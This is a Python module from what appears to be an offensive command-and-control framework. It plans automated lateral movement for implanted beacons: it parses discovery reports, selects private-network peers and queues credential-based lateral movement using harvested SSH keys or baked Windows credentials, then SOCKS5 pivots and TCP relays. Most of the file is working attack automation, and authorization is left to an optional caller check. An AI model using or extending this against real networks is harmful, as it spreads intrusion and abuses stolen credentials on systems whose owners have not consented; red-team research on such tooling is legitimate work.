"""Lateral-movement planning for the autonomous beacon loop.

The planner turns a beacon's discovery reports into an ordered fallback
chain of capability commands:

1. ``lateral:<ip>`` — the beacon itself attempts credential lateral
   (SSH with harvested keys on Linux, WinRM/SMB with baked credentials on
   Windows). This is the cheapest path and needs no tunnel.
2. ``socks:<port>`` — the beacon starts a SOCKS5 listener the operator can
   route tools (``auto_pwn``, ``nmap``) through when credential lateral is
   unavailable.
3. ``proxy:<listen>:<port>:<target>:<port>`` — a 1:1 TCP relay for one
   discovered service, the last-resort path when a full proxy is not
   reachable.

The module is pure: it never touches the network or the filesystem and
never decides authorization. The caller drops peers that fail its scope
check before any command is queued. Only IPv4 literals are accepted so a
banner or credential can never inject another host.

Wire format shared with the Go implant and the C BlackSandBeacon:

- ``lateral:<ip>`` → ``LATERAL_OK <ip> <mechanism>`` or ``LATERAL_FAIL <ip> <reason>``
- ``socks:<port>`` → ``SOCKS_READY <port>``
- ``proxy:<listenIP>:<listenPort>:<targetIP>:<targetPort>`` → ``PROXY_READY <listenAddr>``
- ``discover:`` → ``DISCOVERED_IPS <csv>``
"""

from __future__ import annotations

import ipaddress
import re
from dataclasses import dataclass

DEFAULT_SOCKS_PORT = 1080
DEFAULT_PROXY_PORT = 18080
MAX_PEERS = 4
MAX_PROXY_PORTS = 2

LATERAL_OK_PREFIX = "LATERAL_OK"
LATERAL_FAIL_PREFIX = "LATERAL_FAIL"
SOCKS_READY_PREFIX = "SOCKS_READY"
PROXY_READY_PREFIX = "PROXY_READY"
DISCOVERED_PREFIX = "DISCOVERED_IPS"

_COMMON_LATERAL_PORTS = (445, 5985, 22, 3389)
_SELF_NAMES = frozenset({"", "127.0.0.1", "0.0.0.0", "::1"})
_OUTCOME_RE = re.compile(r"LATERAL_(OK|FAIL)\s+(\d{1,3}(?:\.\d{1,3}){3})(?:\s+(\S+))?", re.IGNORECASE)
_DISCOVERED_RE = re.compile(r"DISCOVERED_IPS\s+([0-9.,\s]+)", re.IGNORECASE)


@dataclass(frozen=True)
class LateralCommand:
    """One lateral capability command and the mechanism it exercises.

    Attributes:
        command: Full command text queued on the C2.
        peer: Target IPv4 the command acts on.
        mechanism: ``cred``, ``socks`` or ``proxy``.
        port: Service port for a ``proxy`` relay, ``0`` otherwise.
    """

    command: str
    peer: str
    mechanism: str
    port: int = 0


def is_ipv4(value: str) -> bool:
    """Return True when *value* is an IPv4 literal."""
    try:
        return ipaddress.ip_address(str(value or "").strip()).version == 4
    except ValueError:
        return False


def is_private_peer(value: str) -> bool:
    """Return True when *value* is a usable private/lab IPv4 peer.

    Loopback, link-local, multicast and the network/broadcast edges of a
    /24 are rejected so discovery noise never becomes a target.
    """
    if not is_ipv4(value):
        return False
    address = ipaddress.ip_address(value)
    if address.is_loopback or address.is_link_local or address.is_multicast or address.is_unspecified:
        return False
    if not address.is_private:
        return False
    return not (str(address).endswith(".0") or str(address).endswith(".255"))


def parse_discovered_ips(records: list[dict]) -> list[str]:
    """Extract every peer IP a beacon reported.

    Reads both the structured ``discovered_ips`` field (Go implant) and a
    ``DISCOVERED_IPS <csv>`` line in the captured output (C beacon).

    Args:
        records: Beacon history records.

    Returns:
        Sorted unique IPv4 literals (unfiltered).
    """
    found: set[str] = set()
    for record in records or ():
        if not isinstance(record, dict):
            continue
        raw = record.get("discovered_ips")
        if isinstance(raw, str) and raw.strip():
            found.update(_split_ips(raw))
        output = str(record.get("output", "") or "")
        for match in _DISCOVERED_RE.finditer(output):
            found.update(_split_ips(match.group(1)))
    return sorted(found)


def parse_lateral_outcomes(records: list[dict]) -> dict[str, dict[str, str]]:
    """Parse ``LATERAL_OK``/``LATERAL_FAIL`` outcomes per peer.

    Args:
        records: Beacon history records.

    Returns:
        Mapping of peer IP to ``{"ok": "1"|"0", "mechanism": str}``; the
        last report for a peer wins.
    """
    outcomes: dict[str, dict[str, str]] = {}
    for record in records or ():
        if not isinstance(record, dict):
            continue
        output = str(record.get("output", "") or "")
        for match in _OUTCOME_RE.finditer(output):
            peer = match.group(2)
            outcomes[peer] = {
                "ok": "1" if match.group(1).upper() == "OK" else "0",
                "mechanism": (match.group(3) or "").strip().lower(),
            }
    return outcomes


def _split_ips(raw: str) -> list[str]:
    """Split a comma/space separated IP list into valid literals."""
    return [token for token in re.split(r"[\s,;]+", raw.strip()) if is_ipv4(token)]


def select_peers(
    discovered: list[str],
    *,
    self_hosts=(),
    exclude=(),
    authorized=None,
    limit: int = MAX_PEERS,
) -> list[str]:
    """Filter discovered addresses into attackable lateral peers.

    Args:
        discovered: Raw discovered IPv4 literals.
        self_hosts: Addresses of the beacon itself and the operator.
        exclude: Peers already handled this run.
        authorized: Optional predicate returning True for in-scope peers.
        limit: Maximum peers returned.

    Returns:
        Ordered, deduplicated peer IPs.
    """
    blocked = {str(host).strip() for host in self_hosts if str(host).strip()}
    blocked |= {str(ip).strip() for ip in exclude if str(ip).strip()}
    peers: list[str] = []
    for candidate in discovered:
        ip = str(candidate or "").strip()
        if ip in blocked or not is_private_peer(ip):
            continue
        if authorized is not None:
            try:
                if not authorized(ip):
                    continue
            except Exception:
                continue
        if ip not in peers:
            peers.append(ip)
        if len(peers) >= max(1, int(limit)):
            break
    return peers


def common_ports(services: object) -> list[int]:
    """Return candidate service ports from a world-model services field.

    Args:
        services: World-model ``services`` mapping, list or ``None``.

    Returns:
        Up to :data:`MAX_PROXY_PORTS` ports, known lateral ports first.
    """
    ports: list[int] = []
    if isinstance(services, dict):
        for key, value in services.items():
            port = value.get("port", key) if isinstance(value, dict) else key
            _push_port(ports, port)
    elif isinstance(services, (list, tuple)):
        for item in services:
            port = item.get("port") if isinstance(item, dict) else item
            _push_port(ports, port)
    for port in _COMMON_LATERAL_PORTS:
        if port not in ports:
            ports.append(port)
        if len(ports) >= MAX_PROXY_PORTS:
            break
    return ports[:MAX_PROXY_PORTS]


def _push_port(ports: list[int], value: object) -> None:
    """Append a valid TCP port when missing."""
    try:
        port = int(value)
    except (TypeError, ValueError):
        return
    if 0 < port < 65536 and port not in ports:
        ports.append(port)


def plan_for_peer(
    peer: str,
    *,
    services: object = None,
    socks_port: int = DEFAULT_SOCKS_PORT,
    proxy_base_port: int = DEFAULT_PROXY_PORT,
    tried=(),
    socks_started: bool = False,
) -> list[LateralCommand]:
    """Return the ordered fallback commands for one peer.

    Args:
        peer: Target IPv4.
        services: World-model services for the peer (port hints).
        socks_port: Port the beacon SOCKS listener binds.
        proxy_base_port: First TCP relay port to try.
        tried: Commands already executed this run.
        socks_started: Whether a SOCKS listener is already up.

    Returns:
        Credential, then SOCKS (once), then per-service TCP relays.
    """
    if not is_ipv4(peer):
        return []
    done = {str(item) for item in tried}
    commands: list[LateralCommand] = []
    cred = f"lateral:{peer}"
    if cred not in done:
        commands.append(LateralCommand(command=cred, peer=peer, mechanism="cred"))
    socks = f"socks:{socks_port}"
    if not socks_started and socks not in done:
        commands.append(LateralCommand(command=socks, peer=peer, mechanism="socks"))
    for offset, port in enumerate(common_ports(services)):
        relay = f"proxy:0.0.0.0:{proxy_base_port + offset}:{peer}:{port}"
        if relay not in done:
            commands.append(LateralCommand(command=relay, peer=peer, mechanism="proxy", port=port))
    return commands


def plan_lateral(
    peers: list[str],
    *,
    services_by_peer: dict[str, object] | None = None,
    socks_port: int = DEFAULT_SOCKS_PORT,
    proxy_base_port: int = DEFAULT_PROXY_PORT,
    tried=(),
    limit: int = MAX_PEERS,
) -> list[LateralCommand]:
    """Build the lateral command batch across several peers.

    Args:
        peers: Attackable peer IPs.
        services_by_peer: Optional services per peer for relay port hints.
        socks_port: Beacon SOCKS listener port.
        proxy_base_port: First TCP relay port.
        tried: Commands already executed this run.
        limit: Maximum peers to plan for.

    Returns:
        Ordered commands, credential first per peer and SOCKS started once.
    """
    services_by_peer = services_by_peer or {}
    done = {str(item) for item in tried}
    planned: list[LateralCommand] = []
    socks_started = False
    for peer in peers[: max(1, int(limit))]:
        batch = plan_for_peer(
            peer,
            services=services_by_peer.get(peer),
            socks_port=socks_port,
            proxy_base_port=proxy_base_port,
            tried=done,
            socks_started=socks_started,
        )
        for item in batch:
            if item.command in done:
                continue
            done.add(item.command)
            planned.append(item)
            if item.mechanism == "socks":
                socks_started = True
    return planned


def next_lateral_commands(
    peers: list[str],
    outcomes: dict[str, dict[str, str]],
    records: list[dict],
    *,
    services_by_peer: dict[str, object] | None = None,
    socks_port: int = DEFAULT_SOCKS_PORT,
    proxy_base_port: int = DEFAULT_PROXY_PORT,
    limit: int = MAX_PEERS,
) -> list[LateralCommand]:
    """Return the next fallback commands, gated by prior outcomes.

    A peer with no outcome yet is asked for credential lateral. A peer
    that reported ``LATERAL_FAIL`` starts the SOCKS listener once; after
    SOCKS is up the remaining failing peers get per-service TCP relays.

    Args:
        peers: Attackable peer IPs.
        outcomes: Per-peer outcomes from :func:`parse_lateral_outcomes`.
        records: Beacon history records (source of already-tried commands).
        services_by_peer: Optional services per peer for relay hints.
        socks_port: Port the beacon SOCKS listener binds.
        proxy_base_port: First TCP relay port.
        limit: Maximum commands returned.

    Returns:
        Ordered commands to queue this round.
    """
    services_by_peer = services_by_peer or {}
    done = {
        str(record.get("command", "")).strip()
        for record in records or ()
        if isinstance(record, dict)
    }
    socks_started = any(cmd.startswith("socks:") for cmd in done)
    planned: list[LateralCommand] = []
    for peer in peers:
        outcome = outcomes.get(peer) or {}
        if outcome.get("ok") == "1":
            continue
        if not outcome:
            command = f"lateral:{peer}"
            if command not in done:
                planned.append(LateralCommand(command=command, peer=peer, mechanism="cred"))
            if len(planned) >= limit:
                break
            continue
        if not socks_started:
            command = f"socks:{socks_port}"
            if command not in done:
                planned.append(LateralCommand(command=command, peer=peer, mechanism="socks"))
                socks_started = True
            if len(planned) >= limit:
                break
            continue
        for offset, port in enumerate(common_ports(services_by_peer.get(peer))):
            command = f"proxy:0.0.0.0:{proxy_base_port + offset}:{peer}:{port}"
            if command in done:
                continue
            planned.append(LateralCommand(command=command, peer=peer, mechanism="proxy", port=port))
            if len(planned) >= limit:
                return planned
    return planned


def mechanism_for(command: str) -> str:
    """Return the lateral mechanism a command exercises."""
    text = str(command or "").strip().lower()
    if text.startswith("lateral:"):
        return "cred"
    if text.startswith("socks:"):
        return "socks"
    if text.startswith("proxy:"):
        return "proxy"
    return ""


__all__ = [
    "DEFAULT_PROXY_PORT",
    "DEFAULT_SOCKS_PORT",
    "DISCOVERED_PREFIX",
    "LATERAL_FAIL_PREFIX",
    "LATERAL_OK_PREFIX",
    "LateralCommand",
    "PROXY_READY_PREFIX",
    "SOCKS_READY_PREFIX",
    "common_ports",
    "is_ipv4",
    "is_private_peer",
    "mechanism_for",
    "next_lateral_commands",
    "parse_discovered_ips",
    "parse_lateral_outcomes",
    "plan_for_peer",
    "plan_lateral",
    "select_peers",
]
